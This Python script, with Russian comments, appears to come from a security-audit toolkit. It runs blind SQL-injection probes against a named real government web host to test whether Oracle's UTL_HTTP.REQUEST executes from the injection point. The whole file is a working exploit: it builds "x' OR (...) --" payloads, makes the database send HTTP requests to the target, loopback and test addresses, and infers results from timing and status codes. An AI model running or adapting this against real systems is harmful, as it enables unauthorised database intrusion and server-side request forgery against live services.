"""Выполняется ли UTL_HTTP.REQUEST из слота инъекции (F-14).

Установлено ранее:
  * `EXECUTE` на `UTL_HTTP` и `UTL_FILE` выдан роли PUBLIC и действует:
    единственная строка `ALL_TAB_PRIVS` для `UTL_HTTP` имеет `GRANTEE='PUBLIC'`
    и `PRIVILEGE='EXECUTE'`, а пакеты видны в `ALL_ARGUMENTS` (контроль
    `DBMS_SYSTEM` не виден — словарь фильтрует по привилегии);
  * любой сбой Oracle приложение отдаёт тем же ответом, что и ложь
    («По заданным критериям данных не найдено»), поэтому «ложь» не
    доказывает ни отказ привилегии, ни отсутствие вызова.

Значит, чтобы доказать выполнение вызова, нужен сигнал шире одного бита:

  1. длина литерала — показывает, что текст вызова дошёл до Oracle целым
     (если фильтр приложения правит URL или имя пакета, длина другая);
  2. время ответа — на «тихом» адресе (10.255.255.1) соединение виснет до
     таймаута UTL_HTTP, а мгновенный ответ означает, что вызов не начался;
  3. код ответа HTTP — `UTL_HTTP.REQUEST` возвращает статус, поэтому
     условие `=200` даёт «истину» при успешном HTTP-обмене.

Запуск: python3 tools/grp/exec_http.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import rows                      # noqa: E402
from rpc import build_frame      # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

FIO = 'Тест Тест Тест'

PROBES = [
    # --- 1. дошёл ли текст вызова целым ------------------------------------
    ('длина литерала URL (21 символ)',
     "LENGTH('http://192.0.2.1:80/')=21"),
    ('длина литерала домена аудируемого хоста (27 символов)',
     "LENGTH('http://grp.nalog.gov.by:80/')=27"),
    ('длина литерала имени вызова (16 символов)',
     "LENGTH('UTL_HTTP.REQUEST')=16"),
    # --- 2. существует ли такой вызов в словаре ----------------------------
    ('в ALL_ARGUMENTS есть подпрограмма REQUEST',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PROCEDURE_NAME='REQUEST')"),
    # --- 3. время ответа: начался ли сетевой обмен ---------------------------
    ('UTL_HTTP.REQUEST на тихий адрес 10.255.255.1 (тайминг)',
     "UTL_HTTP.REQUEST('http://10.255.255.1:80/') IS NOT NULL"),
    ('UTL_HTTP.REQUEST на порт 1 (ожидаемо мгновенный отказ)',
     "UTL_HTTP.REQUEST('http://127.0.0.1:1/') IS NOT NULL"),
    ('UTL_HTTP.REQUEST на петлю, порт 80 (тайминг)',
     "UTL_HTTP.REQUEST('http://127.0.0.1:80/') IS NOT NULL"),
    # --- 4. код ответа HTTP: состоялся ли обмен ------------------------------
    ('UTL_HTTP.REQUEST к аудируемому хосту, код 200',
     "UTL_HTTP.REQUEST('http://grp.nalog.gov.by:80/')=200"),
    ('UTL_HTTP.REQUEST к аудируемому хосту, код 301',
     "UTL_HTTP.REQUEST('http://grp.nalog.gov.by:80/')=301"),
    ('UTL_HTTP.REQUEST к аудируемому хосту, код 404',
     "UTL_HTTP.REQUEST('http://grp.nalog.gov.by:80/')=404"),
    ('UTL_HTTP.REQUEST к аудируемому хосту без указания порта',
     "UTL_HTTP.REQUEST('http://grp.nalog.gov.by/')=200"),
]


def raw(cond):
    """Сырое тело ответа, время и статус."""
    payload = "x' OR (%s) --" % cond
    size = len(payload.encode('utf-8'))
    if size > 100:
        return None, 0.0, 'полезная нагрузка %d B' % size
    started = time.time()
    try:
        st, data, _elapsed = rows.post(build_frame(FIO, payload), timeout=180)
    except Exception as exc:  # noqa: BLE001
        return None, round(time.time() - started, 1), str(exc)[:80]
    return data.decode('utf8', 'replace'), round(time.time() - started, 1), \
        'HTTP %d' % st


def classify(text):
    if text is None:
        return 'нет ответа'
    if '//OK[' in text:
        return 'ИСТИНА'
    if 'ActionException' in text:
        return 'ЛОЖЬ/ОШИБКА'
    if '//EX[' in text:
        return 'ОШИБКА'
    return 'непознанно'


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Признак выполнения вызова: длина литерала совпадает, '
                 'ответ на «тихий» адрес задерживается (Oracle ждёт '
                 'таймаут соединения), а условие по коду HTTP даёт '
                 '«истину». Ложь и ошибка Oracle неразличимы — приложение '
                 'отдаёт их одинаково.'),
        'probes': [],
    }
    out = os.path.join(os.path.dirname(os.path.dirname(
        os.path.dirname(os.path.abspath(__file__)))),
        'data', 'grp', 'exec_http.json')

    def save():
        with open(out, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in PROBES:
        size = len(cond.encode('utf-8'))
        if size > LIMIT:
            log('%-52s условие не помещается (%d б)' % (title, size))
            continue
        text, elapsed, note = raw(cond)
        state['probes'].append({
            'probe': title,
            'result': classify(text),
            'seconds': elapsed,
            'http': note,
            'body': (text or '')[:120],
        })
        log('%-52s %-11s %6.1f с  %s' % (title, classify(text), elapsed, note))
        save()
    log('записано: %s' % out)


if __name__ == '__main__':
    main()
